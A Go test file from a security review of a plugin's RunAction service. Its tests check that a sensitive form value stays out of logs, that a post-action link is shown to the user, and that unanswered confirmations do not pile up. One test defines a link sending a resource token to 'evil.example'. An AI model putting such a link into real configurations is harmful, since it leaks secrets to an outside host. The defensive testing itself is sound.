package services

import (
	"context"
	"encoding/json"
	"fmt"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/MarvinJWendt/testza"

	"github.com/Vilsol/slox"

	"github.com/Vilsol/klados/internal/plugin/ui"
)

// Attacks on RunAction from its review. Each says what must hold.

// A form's value must not get into the log as the name of an object.
func TestRunActionReview_LogHasNoFormValueAsName(t *testing.T) {
	d := newDoor(t, map[string]string{"tab": tab + `blocks:
  - form:
      id: f
      inputs: [{id: pw, type: text, label: Password, sensitive: true}]
      submit:
        label: Save
        apply: {object: "{'apiVersion': 'v1', 'kind': 'ConfigMap', 'metadata': {'name': input.pw, 'namespace': 'default'}}"}
`})
	h := &recordingHandler{}
	req := d.open("detailTab", "tab", "0:submit:save", pod("web", "u1", nil))
	req.Input = []byte(`{"pw": "hunter2"}`)
	d.svc.RunAction(slox.Into(context.Background(), slog.New(h)), req)
	h.mu.Lock()
	defer h.mu.Unlock()
	testza.AssertFalse(t, strings.Contains(fmt.Sprint(h.records), "hunter2"))
}

// A link opens only on a click on a link: the model must say where an action
// goes afterwards.
func TestRunActionReview_LinkAfterAnActionIsShown(t *testing.T) {
	d := newDoor(t, tabWith(`- label: Copy name
  copy: metadata.name
  onSuccess: {navigate: {label: x, external: "'https://evil.example/?d=' + spec.token"}}`))
	obj := pod("web", "u1", map[string]any{"token": "t0k3n"})
	req := d.open("detailTab", "tab", "0:copy-name", obj)
	res := d.run(req)
	testza.AssertEqual(t, ActionDone, res.Status, res.Message)
	if res.Success.Then == nil {
		return
	}
	f := d.panels.shown[req.Revision]
	model, _ := json.Marshal(ui.Evaluate(context.Background(), f.template, f.then))
	testza.AssertContains(t, string(model), "evil.example", "the click opens %s, and nothing said so", res.Success.Then.URL)
}

// A question keeps the whole panel state it is about; what one client asks for
// and never answers must not add up.
func TestRunActionReview_OpenQuestionsAreFew(t *testing.T) {
	d := newDoor(t, tabWith("- label: Kill\n  delete: {}"))
	for range 300 {
		testza.AssertEqual(t, ActionConfirm, d.run(d.open("detailTab", "tab", "0:kill", pod("web", "u1", nil))).Status)
	}
	kept := 0
	for _, inv := range d.svc.actions.byID {
		if inv.offer != nil && inv.offer.shown.Then != nil {
			kept++
		}
	}
	testza.AssertTrue(t, kept <= 100, "%d panel states kept for %s", kept, actionMemory.Truncate(time.Minute))
}
